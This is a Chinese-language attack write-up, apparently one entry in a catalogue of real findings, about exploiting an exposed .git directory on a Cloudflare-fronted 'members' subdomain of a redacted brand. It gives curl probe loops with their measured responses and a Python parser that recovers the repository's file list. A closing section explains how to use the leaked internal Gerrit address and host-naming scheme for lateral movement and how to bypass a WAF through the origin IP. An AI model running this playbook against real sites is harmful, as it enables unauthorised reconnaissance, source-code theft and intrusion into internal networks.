# Cloudflare 前置子域 webroot .git 匿名暴露（独立仓库实例）

> 与 id=1597（`www.<brand>.com.mk`，Apache+PHP，1043 条目 `web-cgs-mk` 快照）、id=1464（nginx 静态站 .git）同成因、不同实例。本条增量：
> ① **CDN 前置（Cloudflare）不代表 .git 被拦**——实测直读全 200；
> ② 目标是**独立仓库**（`web/members.git`，HEAD `aee41eef`），不是主站那份 1043 条快照，只有 26 条路径树；
> ③ 兜底形态与 id=1597 不同（本靶真实 404/218B，不是 catch-all 200），所以**负对照必须按站点实测**，不能照抄别条的 8784B。

## 1. 前置条件

- 子域 document root 即 Git 工作区（CI `git pull` 到 webroot / FTP 整包上传），`.git/` 随工作区上线。
- Web 服务器未拒绝 dotfile（无 `<DirectoryMatch "/\.git">`、无 `.htaccess` 拦截）。
- 目标公网可达；**CDN 前置（Cloudflare）不是障碍**，直接 HTTPS GET 即可，不需要绕源站。
- 零凭据：无 Cookie、无 Authorization，全程只读 GET，间隔 ≥3s。

## 2. 负对照（必做第一步）

```bash
H=members.<brand>.<tld>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36'
curl -sk -A "$UA" -o /dev/null -w 'rand -> %{http_code} %{size_download} %{content_type}\n' \
  "https://$H/zzq9f3a2c-artex-$RANDOM"
```

实测本靶：**404 / 218B / text/html; charset=iso-8859-1**（Apache 真实 404 兜底）。
记下这个三元组；后续任何 200 都必须与它**不同形**（状态码/体积/Content-Type 三者任一不同即可，但正文必须是 git 语法）。

对比：id=1597 那台是 PHP 应用 catch-all，随机路径回 200/8784B text/html —— 所以**别照抄别站的兜底值**，每台各自测。

## 3. 七发定性

```bash
for p in /.git/HEAD /.git/config /.git/refs/heads/master /.git/logs/HEAD /.git/index /.project /.gitignore; do
  f="out$(echo $p | tr / _)"
  printf '%-26s ' "$p"
  curl -sk -A "$UA" -o "$f" -w '%{http_code} %{size_download} %{content_type}\n' "https://$H$p"
  sleep 3
done
```

实测回显：

| 路径 | 状态/体积/类型 | 正文要点 |
|---|---|---|
| /.git/HEAD | 200 / 23B / text/plain; charset=utf-8 | `ref: refs/heads/master` |
| /.git/config | 200 / 272B / text/plain | `[core]` + `[remote "origin"] url = ssh://web@192.168.180.113:29418/web/members.git` |
| /.git/refs/heads/master | 200 / 41B / text/plain | `aee41eefda816e70686e0036d872e2e6a59f6d64` |
| /.git/logs/HEAD | 200 / 377B / text/plain | `clone: from ssh://web@192.168.180.113:29418/web/members.git`；`root@mk-mbet-web-02.<brand>.<tld>`；`pull: Fast-forward`；提交者 `<dev-name>` |
| /.git/index | 200 / 2715B / application/octet-stream | `DIRC` + v2 + 26 条目 |
| /.project | 200 / 300B / text/xml | `<name>members</name>` |
| /.gitignore | 200 / 5B / text/plain | `.idea` |

四条以上均为真实 git 元数据（text/plain / octet-stream），无一条落 218B 兜底页 ⇒ 判定成立，排除伪 200。

## 4. /.git/index 离线解析（git v2/v3）

```python
# python3 parse_git_index.py out_git_index
import struct, sys
d = open(sys.argv[1], 'rb').read()
assert d[:4] == b'DIRC', 'not a git index'
ver, n = struct.unpack('>II', d[4:12])
print('version', ver, 'entries', n)
off, rows = 12, []
for _ in range(n):
    base = off
    sha   = d[off+40:off+60].hex()
    flags = int.from_bytes(d[off+60:off+62], 'big')
    namelen = flags & 0x0FFF
    ns = off + 62
    name = d[ns:ns+namelen].split(b'\x00')[0].decode('utf-8', 'replace')
    entry_len = 62 + namelen
    pad = (8 - entry_len % 8) % 8 or 8      # v2: 至少 1 字节 NUL，8 字节对齐
    off = base + entry_len + pad
    rows.append((name, sha))
for name, sha in rows:
    print(sha, name)
```

本靶产出 26 条目：`css/` 10（`config.rb`、`sass/*.scss`、`stylesheets/**`）、`javascripts/` 9（`*.js`）、根目录 5（`.gitignore`/`.htaccess`/`.project`/`favicon.ico`/`index.html`）、`img/` 1、`php/` 1（`php/functions.php`）。

小仓库（几十条）直接全列；大仓库（千条级，见 id=1597）按目录/扩展名做统计再挑目标。v3 在 flags 后多 2 字节（按 64 计）；v4 前缀压缩 + varint，改走 `git ls-files --index-info` 或 GitHack/git-exporter。

## 5. 判据（四条任一 + 负对照不同形）

1. `/.git/HEAD` 正文是 `ref: refs/heads/<branch>` 或 40 位 hex；
2. `/.git/config` 含 `[remote "origin"]` 且 `url =` 是 git 协议地址；
3. `/.git/index` 首 4 字节 `DIRC`，体积明显不同于兜底页；
4. `/.git/logs/HEAD` 含 `clone: from` / `pull:` / `commit:` 等 reflog 语法。

## 6. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 所有路径与负对照同形（200 + 同体积 HTML） | 应用 catch-all / SPA rewrite | 按第 2 步三元组否决，别在伪 200 上做结论 |
| `.git/*` 返回 HTML 兜底 | 伪 200 | 同上 |
| `/.git/HEAD` 200 但 `/.git/index` 404 | 只同步了 refs，没带 index | 停在「分支 + commit + 部署主机 + reflog」层，仍有情报价值 |
| 全部 403 | 边缘 WAF / CDN 拦 dotfile | `dig` 找直连源站 IP 或历史子域，`--resolve` 钉死；但本靶证明 **CF 前置不必然拦**，先实测 |
| `/.git/objects/**` 全落兜底 | objects 被 rsync/CI 排除或只有 pack | 查 `/objects/info/packs`，同形即收手，源码还原上限由 loose object 决定 |

## 7. 泄露面与后续用法

- **内网资产**：`ssh://web@192.168.180.113:29418/web/members.git` —— 内网 Gerrit（29418 是 Gerrit SSH 端口）地址 + 内网网段，可直接作为横向前的测绘输入（后续若能落到内网/SSRF，优先打 29418 与 80/8080 上的 Gerrit Web）。
- **部署拓扑**：`mk-mbet-web-02.<brand>.<tld>` 命名规则（`mk-<brand>-web-<NN>`），可据此枚举同族主机；`root@` 说明 CI/部署以 root 拉取，进一步说明该机权限模型。
- **源码结构**：26 条路径树定位 `php/functions.php` 与 `javascripts/*.js`，可用于前端接口/后端入口定点验证；`.htaccess` 直读可确认 rewrite 与保护规则。
- **同族横向**：同品牌每个子域（members / help / beta / 主站 / 各国家站）都要单独试 —— 本靶就是第四台同族主机复现同一部署卫生问题，但仓库独立，主站结论不能替代。